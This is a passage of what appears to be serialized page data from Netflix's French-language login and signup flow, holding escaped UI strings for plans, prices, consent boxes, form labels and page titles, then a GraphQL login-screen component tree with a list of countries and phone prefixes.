                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel,\x20Mobile\x2B\x20et\x20Mobile.",
                  text_disclaimer_people_dbt_latam_sssp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Smart\x2B\x20et\x20Smart.",
                  text_disclaimer_people_dbt_latam_sbsp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel\x20et\x20Smart.",
                  text_disclaimer_people_dbt_latam_ssplussp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20l\x27offre\x20Smart\x2B.",
                  text_disclaimer_people_dbt_latam_all:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel,\x20Smart\x2B\x20et\x20Smart.",
                  text_disclaimer_people_dbt_latam_splus_all:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel\x20et\x20Smart\x2B.",
                  text_disclaimer_people_dbt_latam_eng_sssp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Mobile\x2B\x20et\x20Mobile.",
                  text_disclaimer_people_dbt_latam_eng_sbsp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel\x20et\x20Mobile.",
                  text_disclaimer_people_dbt_latam_eng_ssplussp:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20l\x27offre\x20Mobile\x2B.",
                  text_disclaimer_people_dbt_latam_eng_all:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel,\x20Mobile\x2B\x20et\x20Mobile.",
                  text_disclaimer_people_dbt_latam_eng_splus_all:
                    "Seules\x20les\x20personnes\x20qui\x20vivent\x20avec\x20vous\x20peuvent\x20utiliser\x20votre\x20compte.\x20Regardez\x20Netflix\x20en\x20simultan\u00E9\x20sur\x204\u00A0appareils\x20diff\u00E9rents\x20avec\x20l\x27offre\x20Premium,\x20sur\u00A02\x20avec\x20l\x27offre\x20Standard,\x20et\x20sur\u00A01\x20avec\x20les\x20offres\x20Essentiel\x20et\x20Mobile\x2B.",
                  text_video_quality_4khdr_v2: "4K\x20\x2B\x20HDR",
                  text_video_quality_1080p: "1080p",
                  text_video_quality_720p: "720p",
                  text_video_quality_480p: "480p",
                  text_price_after:
                    "Tarif\x20mensuel\x20apr\u00E8s\x20le\x20mois\x20gratuit\x20qui\x20se\x20termine\x20le\x20{endDate}",
                  text_price_after_pretax:
                    "Tarif\x20\x28hors\x20taxe\x29\x20apr\u00E8s\x20le\x20mois\x20gratuit\x20qui\x20se\x20termine\x20le\x20{endDate}",
                  text_price_after_anytrial:
                    "Tarif\x20mensuel\x20apr\u00E8s\x20l\x27essai\x20gratuit\x20qui\x20se\x20termine\x20le\x20{endDate}",
                  text_price_after_anytrial_pretax:
                    "Tarif\x20\x28hors\x20taxe\x29\x20apr\u00E8s\x20l\x27essai\x20gratuit\x20qui\x20se\x20termine\x20le\x20{endDate}",
                  text_watch_on_mobile_phone_tablet_computer:
                    "Netflix\x20sur\x20votre\x20smartphone,\x20tablette\x20et\x20ordinateur",
                  text_watch_on_mobile_phone_and_tablet:
                    "Netflix\x20sur\x20votre\x20mobile\x20et\x20tablette",
                  text_watch_on_tv_computer:
                    "Netflix\x20sur\x20votre\x20TV\x20et\x20ordinateur",
                  text_watch_on_tv: "Netflix\x20sur\x20votre\x20TV",
                  text_hd_available: "HD\x20disponible",
                  text_ultra_hd: "Ultra\u00A0HD\x20disponible",
                  text_hdr_available:
                    "HDR\x20\x28High\x20Dynamic\x20Range\x29\x20disponible",
                  text_quality_audio: "Meilleure\x20qualit\u00E9\x20audio",
                  text_supplemental_content:
                    "Bonus\x20et\x20secrets\x20de\x20tournage\x20exclusifs",
                  text_screens_same_time:
                    "\u00C9crans\x20disponibles\x20en\x20simultan\u00E9",
                  text_watchable_devices_v2:
                    "Acc\u00E9dez\x20\u00E0\x20Netflix\x20sur\x20votre\x20TV,\x20ordinateur,\x20smartphone\x20et\x20tablette",
                  text_unlimited_watching:
                    "Films\x20et\x20s\u00E9ries\x20en\x20illimit\u00E9",
                  text_cancel_anytime: "Annulable\x20\u00E0\x20tout\x20moment",
                  text_first_month_free: "Premier\x20mois\x20gratuit",
                  text_download_on_the_go:
                    "Contenu\x20t\u00E9l\u00E9chargeable\x20et\x20accessible\x20hors\x20ligne",
                  text_stream_or_download:
                    "Streaming\x20instantan\u00E9\x20et\x20lecture\x20hors\x20connexion",
                  text_save_data_download:
                    "Contenu\x20t\u00E9l\u00E9chargeable\x20pour\x20\u00E9conomiser\x20vos\x20donn\u00E9es",
                  text_stream_stream_or_offline:
                    "Streaming\x20instantan\u00E9\x20et\x20mode\x20hors\x20ligne",
                  text_devices_offline:
                    "Nombre\x20d\x27appareils\x20pour\x20le\x20mode\x20hors\x20ligne",
                  monthly_price: "Abonnement\x20mensuel",
                  monthly_price_pretax:
                    "Abonnement\x20mensuel\x20\x28hors\x20taxe\x29",
                  text_monthly_price_no_end_date:
                    "Tarif\x20mensuel\x20apr\u00E8s\x20le\x20mois\x20gratuit",
                  text_monthly_price_no_end_date_pretax:
                    "Tarif\x20mensuel\x20\x28hors\x20taxe\x29\x20apr\u00E8s\x20le\x20mois\x20gratuit",
                  text_cost: "Prix",
                  text_cost_pretax: "Prix\x20\x28hors\x20taxe\x29",
                  text_video_quality: "Qualit\u00E9\x20vid\u00E9o",
                  text_resolution: "R\u00E9solution",
                  text_hdr: "HDR\x20disponible",
                  text_watchable_devices_icons:
                    "Appareils\x20sur\x20lesquels\x20vous\x20pouvez\x20regarder\x20Netflix",
                  text_device_phone: "T\u00E9l\u00E9phone",
                  text_device_tablet: "Tablette",
                  text_device_computer: "Ordinateur",
                  text_device_tv: "TV",
                  text_video_quality_high: "\u00C9lev\u00E9e",
                  text_video_quality_fullhd: "Full\u00A0HD",
                  text_video_quality_ultrahd: "Ultra\u00A0HD",
                  text_video_quality_plushdr: "\x2BHDR",
                  text_video_quality_basichd: "HD",
                  text_video_quality_4khdr: "4K\x2BHDR",
                  text_video_quality_hd: "HD",
                  text_video_quality_good: "Bonne",
                  text_video_quality_fair: "Normale",
                  text_video_quality_better: "Meilleure",
                  text_video_quality_great: "Excellente",
                  text_video_quality_best: "Optimale",
                  text_video_quality_basic: "Essentiel",
                  text_video_quality_standard: "Standard",
                  text_video_quality_premium: "Premium",
                },
                "_a\x2Fcomponents_choosePlan": { ZDSzms: "Offre\x20actuelle" },
                "signup\x2Fsimplicity\x2FplanSelection": {
                  text_video_and_sound_quality:
                    "Qualit\u00E9\x20vid\u00E9o\x20et\x20audio",
                  text_download_devices:
                    "Appareils\x20autoris\u00E9s\x20pour\x20le\x20t\u00E9l\u00E9chargement",
                  text_spatial_audio:
                    "Audio\x20spatial\x20\x28son\x20immersif\x29",
                  text_number_of_streams:
                    "Appareils\x20que\x20les\x20personnes\x20de\x20votre\x20foyer\x20peuvent\x20regarder\x20en\x20m\u00EAme\x20temps",
                  text_ads: "Pubs",
                  text_no_ads: "Sans\x20pub",
                  text_num_download_devices:
                    "Appareils\x20mobiles\x20sur\x20lesquels\x20vous\x20pouvez\x20t\u00E9l\u00E9charger",
                  tag_most_popular: "La\x20plus\x20populaire",
                  tag_top_quality: "La\x20meilleure\x20qualit\u00E9",
                  tag_best_price: "Meilleur\x20tarif",
                },
                "signup\x2Fsimplicity\x2Fbundle": {
                  extra_cost_v2:
                    "{ADDITIONAL_COST}\x20de\x20plus\x20par\x20mois\x2A",
                  included_in_partner_package:
                    "Inclus\x20dans\x20votre\x20offre\x20{PARTNER}.",
                },
                "account\x2FChangePlan": {
                  zAFArW:
                    "{BUNDLEUPGRADECOST}\x20de\x20plus\x20par\x20mois\x20sur\x20votre\x20facture\x20{PARTNER}.\x2A",
                  esmof1:
                    "{BUNDLEUPGRADECOST}\x20de\x20plus\x20par\x20mois\x20\x28hors\x20taxe\x29\x20sur\x20votre\x20facture\x20{PARTNER}.\x2A",
                  N9j4WC:
                    "{BUNDLEUPGRADECOST}\x20de\x20moins\x20par\x20mois\x20sur\x20votre\x20facture\x20{PARTNER}.\x2A",
                  agTIG7:
                    "{BUNDLEUPGRADECOST}\x20de\x20moins\x20par\x20mois\x20\x28hors\x20taxe\x29\x20sur\x20votre\x20facture\x20{PARTNER}.\x2A",
                  "szVyV\x2F":
                    "Appara\u00EEt\x20actuellement\x20sur\x20votre\x20facture\x20{PARTNER}.",
                  "changeplan.planname.bundle.included":
                    "Inclus\x20dans\x20votre\x20facture\x20{PARTNER}.",
                  "changeplan.planname.bundle.confirm_modal.additional.amount.v2":
                    "\x28{BUNDLEUPGRADECOST}\x20de\x20plus\x20par\x20mois\x20sur\x20votre\x20facture\x20{PARTNER}\x29",
                  "changeplan.planname.bundle.confirm_modal.additional.amount.pretax.v2":
                    "\x28{BUNDLEUPGRADECOST}\x20de\x20plus\x20par\x20mois\x20\x28hors\x20taxe\x29\x20sur\x20votre\x20facture\x20{PARTNER}\x29",
                  "8XGLDN":
                    "\x28{BUNDLEUPGRADECOST}\x20de\x20moins\x20par\x20mois\x20sur\x20votre\x20facture\x20{PARTNER}\x29",
                  "\x2FlJRXF":
                    "\x28{BUNDLEUPGRADECOST}\x20de\x20moins\x2Fplus\x20par\x20mois\x20\x28hors\x20taxe\x29\x20sur\x20votre\x20facture\x20{PARTNER}\x29",
                  "changeplan.planname.bundle.confirm_modal.included":
                    "\x28Inclus\x20dans\x20votre\x20facture\x20{PARTNER}\x29",
                  Myegf2:
                    "\x28Appara\u00EEt\x20actuellement\x20sur\x20votre\x20facture\x20{PARTNER}\x29",
                },
                "\x40nf-web-ui\x2Fcore": {
                  "\x2BDhMGg": "Offre\x20actuelle",
                  xfjAIx: "Prochaine\x20offre",
                  OvjSt4: "{firstName}\x20{lastName}",
                  Qi9Q46:
                    "Verrouillage\x20de\x20profil\x20du\x20compte\x20\u2013\x20Netflix",
                },
                "_a\x2Fab_62023": { "7alqq\x2B": "En\x20savoir\x20plus" },
                "_a\x2Fsrc_screens": {
                  scZriQ:
                    "Masque\x20les\x20instructions\x20pour\x20trouver\x20votre\x20ID\x20UPI.",
                  aMAWwK:
                    "Fen\u00EAtre\x20modale\x20pr\u00E9sentant\x20des\x20instructions\x20pour\x20trouver\x20votre\x20ID\x20UPI.",
                  Tp5buw: "exemple\x40upi",
                },
                "signup\x2Fsimplicity\x2Fcommon": {
                  label_steps_indicator_lowercase:
                    "\u00C9tape\x20\x3Cb\x3E{currentStep}\x3C\x2Fb\x3E\x20sur\x20\x3Cb\x3E{totalSteps}\x3C\x2Fb\x3E",
                },
                "signup\x2Fsimplicity\x2Fregistration": {
                  label_email_consent_opt_in:
                    "Oui,\x20envoyez-moi\x20les\x20offres\x20sp\u00E9ciales\x20de\x20Netflix\x20par\x20e-mail.",
                  label_email_consent_opt_in_optional:
                    "Oui,\x20envoyez-moi\x20les\x20offres\x20sp\u00E9ciales\x20de\x20Netflix\x20par\x20e-mail.\x20\x28Facultatif\x29",
                  label_email_consent_opt_out:
                    "Je\x20ne\x20souhaite\x20pas\x20recevoir\x20les\x20offres\x20sp\u00E9ciales\x20de\x20Netflix\x20par\x20e-mail.",
                  field_label_password_v2:
                    "Saisissez\x20votre\x20mot\x20de\x20passe",
                  field_label_email: "E-mail",
                  field_label_confirm_password:
                    "Confirmez\x20votre\x20mot\x20de\x20passe",
                },
                "signup\x2Fsimplicity\x2FobtainConsent": {
                  "label_missing_consent.v2":
                    "Vous\x20devez\x20confirmer\x20que\x20vous\x20avez\x20lu\x20et\x20que\x20vous\x20acceptez\x20les\x20Conditions\x20d\x27utilisation\x20pour\x20continuer.",
                },
                "addon\x2Fowner\x2FbeneficiaryEmailSetup": {
                  to_name_placeholder: "Son\x20nom",
                  to_email_placeholder: "Son\x20adresse\x20e-mail",
                  from_name_placeholder: "Votre\x20nom",
                },
                "addon\x2Fbeneficiary\x2FprofileCreation": {
                  "profile.name": "Nom\x20de\x20profil",
                },
                "addon\x2Fbeneficiary\x2FpasswordCreation": {
                  "password.label": "Votre\x20mot\x20de\x20passe",
                  "emailaddress.label": "Votre\x20adresse\x20e-mail",
                },
                "onboarding\x2FdeviceSurvey": {
                  "device.survey.option.tv":
                    "Smart\u00A0TV\x20ou\x20lecteur\x20Blu-ray\x20connect\u00E9",
                  "device.survey.option.mobile": "Smartphone\x20ou\x20tablette",
                  "device.survey.option.desktop":
                    "Ordinateur\x20de\x20bureau\x20ou\x20portable",
                  "device.survey.option.streamingMediaPlayer":
                    "Lecteur\x20de\x20streaming",
                  "device.survey.option.setTopBox": "D\u00E9codeur",
                },
                "account\x2FPhoneNumber": {
                  "phone.page.input.label.phone": "Num\u00E9ro\x20de\x20mobile",
                  "phone.page.input.label.sms_consent":
                    "Oui,\x20je\x20souhaite\x20recevoir\x20par\x20SMS\x20des\x20offres\x20sp\u00E9ciales,\x20des\x20mises\x20\u00E0\x20jour\x20et\x20des\x20informations\x20sur\x20les\x20films\x20et\x20s\u00E9ries\x20Netflix.",
                },
                "_a\x2Fonboarding_simplicity": {
                  "x\x2BSkFg":
                    "Veuillez\x20vous\x20assurer\x20que\x20le\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20ins\u00E9r\u00E9\x20est\x20valide",
                  "8PaKTH":
                    'Oui,\x20je\x20consens\x20\u00E0\x20la\x20collecte\x20et\x20\u00E0\x20l\x27utilisation\x20de\x20mes\x20donn\u00E9es\x20personnelles\x20conform\u00E9ment\x20\u00E0\x20la\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fprivacy"\x20target\x3D"_blank"\x20rel\x3D"noopener\x20noreferrer"\x3ED\u00E9claration\x20de\x20confidentialit\u00E9\x3C\x2Fa\x3E.\x20\x3Ca\x20href\x3D"https:\x2F\x2Fhelp.netflix.com\x2Flegal\x2Fkr-processing-details"\x20target\x3D"_blank"\x20rel\x3D"noopener\x20noreferrer"\x3E\x28D\u00E9tails\x29\x3C\x2Fa\x3E',
                  IjOX50:
                    "Pour\x20continuer,\x20vous\x20devez\x20confirmer\x20que\x20vous\x20avez\x20lu\x20les\x20Conditions\x20d\x27utilisation\x20et\x20que\x20vous\x20les\x20acceptez.",
                  lPwSzC:
                    "Modifier\x20le\x20nom\x20pour\x20le\x20profil\x20{profileName}",
                  "5Tc\x2BI6":
                    "Ajouter\x20un\x20nom\x20pour\x20le\x20nouveau\x20profil",
                  "7iNlhu":
                    "Erreur.\x20Les\x20noms\x20doivent\x20comporter\x20moins\x20de\x2050\u00A0caract\u00E8res.",
                  fPXq1j:
                    "Erreur.\x20Les\x20caract\u00E8res\x20suivants\x20ne\x20peuvent\x20pas\x20\u00EAtre\x20utilis\u00E9s\x20pour\x20les\x20noms\u00A0:\x20{invalidChars}",
                  s21ZZV:
                    "Erreur.\x20Chaque\x20nom\x20ne\x20peut\x20\u00EAtre\x20utilis\u00E9\x20qu\x27une\x20seule\x20fois.",
                  kRONOA:
                    "Erreur.\x20Le\x20profil\x20principal\x20ne\x20peut\x20pas\x20\u00EAtre\x20supprim\u00E9.",
                },
                "account\x2FProfileEmail": {
                  error_email:
                    "Veuillez\x20entrer\x20une\x20adresse\x20e-mail\x20valide\x20entre\x205\x20et\x2050\u00A0caract\u00E8res\x20\x28nom\x40exemple.com\x29.",
                },
                "onboarding\x2FaddProfiles": {
                  "kidsprofiles.checkbox.kids": "enfants",
                  "addprofiles.label.name": "Nom",
                },
                "account\x2FProfileTransfer": {
                  XVoPnk:
                    "Adresse\x20e-mail\x20ou\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone",
                  NkO2L0: "Mot\x20de\x20passe",
                },
                "gift\x2Fcommon": {
                  "gift.label.email": "E-mail",
                  "gift.label.zip.code": "Code\x20postal",
                },
                "gift\x2Ferrors": {
                  "\x2BU5bzF":
                    "Veuillez\x20saisir\x20une\x20adresse\x20e-mail\x20valide.",
                  ZZyRHV: "L\x27adresse\x20e-mail\x20est\x20obligatoire.",
                  "n\x2BfDSk":
                    "L\x27e-mail\x20doit\x20comporter\x20entre\u00A0{minLength}\x20et\u00A0{maxLength}\x20caract\u00E8res.",
                  CWaxea: "Le\x20code\x20postal\x20est\x20obligatoire.",
                  "7q04Nk":
                    "Veuillez\x20saisir\x20un\x20code\x20postal\x20valide.",
                },
                "signup\x2Fcommon": {
                  metaDescriptionSignupEntryPoint:
                    "S\u00E9lectionnez\x20l\x27offre\x20Netflix\x20qui\x20vous\x20convient.\x20Vous\x20pouvez\x20le\x20changer\x20ou\x20l\x27annuler\x20\u00E0\x20tout\x20moment.",
                  metaDescription:
                    "Regardez\x20des\x20films\x20et\x20des\x20s\u00E9ries\x20Netflix\x20en\x20ligne,\x20sur\x20votre\x20smart\u00A0TV,\x20console\x20de\x20jeu,\x20PC,\x20Mac,\x20smartphone,\x20tablette\x20et\x20bien\x20plus.",
                  metaKeywords:
                    "regarder\x20films,\x20films\x20en\x20ligne,\x20regarder\x20TV,\x20TV\x20en\x20ligne,\x20s\u00E9ries\x20TV\x20en\x20ligne,\x20regarder\x20s\u00E9ries,\x20streaming\x20films,\x20streaming\x20s\u00E9ries,\x20streaming\x20instantan\u00E9,\x20regarder\x20en\x20ligne,\x20films,\x20regarder\x20films\x20{country},\x20regarder\x20TV\x20en\x20ligne,\x20sans\x20t\u00E9l\u00E9charger,\x20films\x20en\x20entier",
                  metaDescriptionTitleSynopsis:
                    "{synopsis}\x20{title}\x20sur\x20Netflix.",
                  metaTitleTitlePageWatch:
                    "{title}\x20\x7C\x20Regarder\x20sur\x20Netflix",
                  metaTitleTitlePage:
                    "Regardez\x20{title}\x20en\x20ligne\x20\x7C\x20Netflix",
                  metaTitleTitlePageNoIndex: "{title}\x20\x7C\x20Netflix",
                  metaTitleSignupEntryPoint:
                    "Offres,\x20tarifs\x20et\x20inscription\x20Netflix",
                  metaTitle:
                    "Netflix\x20-\x20Regardez\x20des\x20s\u00E9ries\x20en\x20ligne,\x20Regardez\x20des\x20films\x20en\x20ligne",
                  metaTitleTVSignup:
                    "Netflix\u00A0:\x20inscription\x20avec\x20un\x20code\u00A0TV",
                  metaTitleWithCountry:
                    "Netflix\x20{country}\x20-\x20Regardez\x20des\x20s\u00E9ries\x20en\x20ligne,\x20Regardez\x20des\x20films\x20en\x20ligne",
                },
                "_a\x2Freact": {
                  a9XhEv:
                    "Tout\x20un\x20monde\x20de\x20divertissement,\x20avec\x20juste\x20quelques\x20courtes\x20pauses\x20pub.\x20D\u00E9couvrez\x20l\x27offre\x20Standard\x20avec\x20pub\x20sur\x20Netflix.",
                  ZCJ1E3:
                    "Netflix\x20avec\x20pub,\x20\u00E0\x20partir\x20de\u00A0{planPrice}",
                  Xg4PnR:
                    "\x20Confirmer\x20le\x20num\u00E9ro\x20de\x20t\u00E9l\u00E9phone\x20-\x20Compte\x20-\x20Netflix",
                  X0Ra6L:
                    "G\u00E9rer\x20l\x27acc\u00E8s\x20au\x20compte\x20-\x20Compte\x20-\x20Netflix",
                  T9AliT: "Identification\x20refus\u00E9e",
                  UOfelZ:
                    "Modifier\x20le\x20profil\x20\u2013\x20Compte\x20\u2013\x20Netflix",
                },
                "common\x2FpageTitles": {
                  "page.title.accountSettings":
                    "Param\u00E8tres\x20du\x20compte\x20-\x20Netflix",
                  "page.title.languageSettings":
                    "Param\u00E8tres\x20de\x20langue\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.contentRestrictionSettings":
                    "Restrictions\x20d\x27acc\u00E8s\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.profileLockSettings":
                    "Verrouillage\x20de\x20profil\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.viewingActivity":
                    "Historique\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.ratingActivity":
                    "\u00C9valuations\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.subtitleSettings":
                    "Affichage\x20des\x20sous-titres\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.playbackSettings":
                    "Param\u00E8tres\x20de\x20lecture\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.communicationSettings":
                    "Param\u00E8tres\x20de\x20communication\x20-\x20Compte\x20-\x20Netflix",
                  "page.title.default": "Netflix",
                },
                "_a\x2Faccount_previewClub": {
                  "j\x2F93\x2BV":
                    "Club\x20En\x20avant-premi\u00E8re\x20Netflix",
                },
                "_a\x2Faccount_sapphire": {
                  yJWU8Z: "Abonnement\x20du\x20compte\x20\u2013\x20Netflix",
                  BAcIuH:
                    "S\u00E9curit\u00E9\x20du\x20compte\x20\u2013\x20Netflix",
                  Xpw3R3: "Appareils\x20du\x20compte\x20\u2013\x20Netflix",
                  iVRGYh: "Profils\x20du\x20compte\x20\u2013\x20Netflix",
                },
              },
            },
            graphqlClcs: {
              data: {
                '{"query":"clcsHook","variables":{"locale":"fr-FR","flowName":"loginWeb","parameters":[{"name":"inputUserJourneyNode","value":{"stringValue":"LOGIN"}},{"name":"growthAction","value":{"stringValue":"INITIATE_USER_JOURNEY"}},{"name":"isAllocatedToHellfireCell","value":{"booleanValue":true}},{"name":"flwssn","value":{"stringValue":"fa88b66c-0a50-4b93-8937-8f6bd9b97d7c"}},{"name":"isClcsLoginEnabled","value":{"booleanValue":true}}]}}':
                  {
                    clcsHook: {
                      __typename: "CLCSScreen",
                      cache: null,
                      componentTree: {
                        __typename: "CLCSComponentTree",
                        asyncNodes: [],
                        nodes: [
                          {
                            __typename: "CLCSText",
                            testId: "header",
                            componentType: "CLCSText",
                            key: "key_17",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "Saisissez\x20vos\x20informations\x20pour\x20vous\x20identifier",
                            },
                            richContent: null,
                            textLinkType: null,
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground",
                            },
                            linkEffects: null,
                            textSemanticElement: "H1",
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "headline-small",
                            },
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSText",
                            testId: "subheader",
                            componentType: "CLCSText",
                            key: "key_18",
                            loggingViewName: null,
                            trackingInfo: null,
                            overflowWrap: null,
                            plainContent: {
                              __typename: "GrowthLocalizedString",
                              value:
                                "R\u00E9activez\x20votre\x20compte\x20Netflix.",
                            },
                            richContent: null,
                            textLinkType: null,
                            accessibilityDescription: null,
                            alignment: null,
                            alignmentResponsive: null,
                            color: {
                              __typename: "CLCSDesignColor",
                              token: "foreground-subtle",
                            },
                            linkEffects: null,
                            textSemanticElement: "H2",
                            typography: {
                              __typename: "CLCSDesignTypography",
                              token: "title-small",
                            },
                            typographyResponsive: null,
                            visibilityThreshold: null,
                          },
                          {
                            __typename: "CLCSVerticalStack",
                            testId: null,
                            componentType: "CLCSVerticalStack",
                            key: "key_19",
                            semanticElement: null,
                            children: [
                              {
                                __typename: "CLCSText",
                                componentType: "CLCSText",
                                key: "key_17",
                              },
                              {
                                __typename: "CLCSText",
                                componentType: "CLCSText",
                                key: "key_18",
                              },
                            ],
                            contentJustification: null,
                            contentSpacing: null,
                            contentSpacingSize: {
                              __typename: "CLCSDesignSpaceSize",
                              token: "space-8",
                            },
                            itemAlignment: "STRETCH",
                            maxWidth: null,
                            style: null,
                          },
                          {
                            __typename: "CLCSEmailPhoneInput",
                            testId: "field-userLoginId",
                            componentType: "CLCSEmailPhoneInput",
                            key: "key_20",
                            inputCountryCodeField: {
                              __typename: "CLCSStringField",
                              initialSensitiveValue: {
                                __typename: "CLCSPlainString",
                                value: "33",
                              },
                              initialStringValue: "33",
                              shouldEncrypt: null,
                              validations: [],
                              fieldType: "CLCSStringField",
                              id: "countryCode",
                              persistedCacheKey: null,
                              loggingInputKind: "countryCode",
                            },
                            countryIsoCodeField: {
                              __typename: "CLCSStringField",
                              initialSensitiveValue: {
                                __typename: "CLCSPlainString",
                                value: "FR",
                              },
                              initialStringValue: "FR",
                              shouldEncrypt: null,
                              validations: [],
                              fieldType: "CLCSStringField",
                              id: "countryIsoCode",
                              persistedCacheKey: null,
                              loggingInputKind: "countryIsoCode",
                            },
                            countryLabel: {
                              __typename: "GrowthLocalizedString",
                              value: "Pays",
                            },
                            countryOptions: [
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQUb_",
                                code: "AF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Afghanistan",
                                },
                                phoneCodePrefix: "93",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViWkH_",
                                code: "ZA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Afrique\x20du\x20Sud",
                                },
                                phoneCodePrefix: "27",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQUz_",
                                code: "AL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Albanie",
                                },
                                phoneCodePrefix: "355",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRFr_",
                                code: "DZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Alg\u00E9rie",
                                },
                                phoneCodePrefix: "213",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViREX_",
                                code: "DE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Allemagne",
                                },
                                phoneCodePrefix: "49",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQUT_",
                                code: "AD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Andorre",
                                },
                                phoneCodePrefix: "376",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQU__",
                                code: "AO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Angola",
                                },
                                phoneCodePrefix: "244",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQUn_",
                                code: "AI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Anguilla",
